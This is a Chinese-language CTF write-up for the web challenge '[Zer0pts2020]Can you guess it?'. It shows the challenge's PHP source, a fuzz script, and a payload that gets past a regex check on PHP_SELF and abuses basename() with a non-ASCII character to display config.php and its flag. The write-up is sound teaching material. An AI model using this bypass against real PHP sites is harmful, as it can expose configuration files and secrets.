---
title: "[Zer0pts2020]Can you guess it?"
category: "笔记"
date: "2024-05-30T03:46:00+08:00"
slug: "buu-zer0pts2020-can-you-guess-it"
excerpt: "考点：正则匹配 basename绕过 $\\ SERVER\\['PHP\\ SELF'\\]全局变量。进来之后直接点source查看源代码 此时我们着重注意的是 通过highlight\\ file函…"
tags: ["CTF","BUUCTF","Web"]
image: "/assets/template/hero-music.webp"
cardPosition: "50% 50%"
---

## 考点：正则匹配 basename绕过 $\_SERVER\['PHP\_SELF'\]全局变量

![](/assets/legacy/5f3205f93512.webp)

进来之后直接点source查看源代码

```php
<?php
include 'config.php'; // FLAG is defined in config.php

if (preg_match('/config\.php\/*$/i', $_SERVER['PHP_SELF'])) {
  exit("I don't know what you are thinking, but I won't let you read it :)");
}

if (isset($_GET['source'])) {
  highlight_file(basename($_SERVER['PHP_SELF']));
  exit();
}

$secret = bin2hex(random_bytes(64));
if (isset($_POST['guess'])) {
  $guess = (string) $_POST['guess'];
  if (hash_equals($secret, $guess)) {
    $message = 'Congratulations! The flag is: ' . FLAG;
  } else {
    $message = 'Wrong.';
  }
}
?>
```

此时我们着重注意的是

```php
<?php
include 'config.php'; // FLAG is defined in config.php

if (preg_match('/config\.php\/*$/i', $_SERVER['PHP_SELF'])) {
  exit("I don't know what you are thinking, but I won't let you read it :)");
}

if (isset($_GET['source'])) {
  highlight_file(basename($_SERVER['PHP_SELF']));
  exit();
}
```

通过highlight\_file函数去访问config.php，如果想到这里的话我们需要通过两层验证
第一层是preg\_match('/config.php/\*$/i', $\_SERVER\['PHP\_SELF'\])
首先我们先了解一下$\_SERVER\['PHP\_SELF'\]的返回值是什么，
如果url是：[http://xxx/index.php/a.php/a/b/c/d/?a=1](http://xxx/index.php/a.php/a/b/c/d/?a=1) $\_SERVER\['PHP\_SELF'\]的值就是index.php/a.php/a/b/c/d/?a=1
了解完我们给preg\_match提供的变量是什么之后，可以了解到正则匹配的是是否以"config.php"后面跟着任意数量的斜杠（包括没有斜杠的情况）作为结尾，并且这个匹配过程是不区分大小写的。
也就是说我们只要在/config.php/{这里添加任何东西}都可以绕过，因为我们没有以config.php结尾
现在我们如果想调用highlight\_file函数，首先我们有的payload是/config.php/?source
但是这里还有一个函数basename();这里用到的是这个函数的特性举个例子

```php
<?php
$file = $_GET['file'];
echo basename($file);

%ff是不可见字符
http://localhost/?file=%ffindex.php/%ff
//index.php
http://localhost/?file=%ffindex.php
//index.php
http://localhost/?file=index.php%ff
//index.php
http://localhost/?file=index.php/%2b
//+
```

经过fuzz可以得知basename()识别不了一部分不可见字符和中文字符从而达到绕过的作用
也就是说如果我们的payload是/config.php/啊?source此时返回的是config.php
fuzz脚本

```php
<?php
highlight_file(__FILE__);
$filename = 'index.php';
for($i=0; $i<255; $i++){
    $filename = $filename.'/'.chr($i);
    if(basename($filename) === "index.php"){
        echo $i.'<br>';
    }
    $filename = 'index.php';
}
```

因为我们的代码是存放在index.php当中的所以我们要在开头加上/index.php/起到一个函数调用的效果
最终我们的payload为

```
/index.php/config.php/啊?source
```

![](/assets/legacy/183c20bcd426.webp)

得到flag
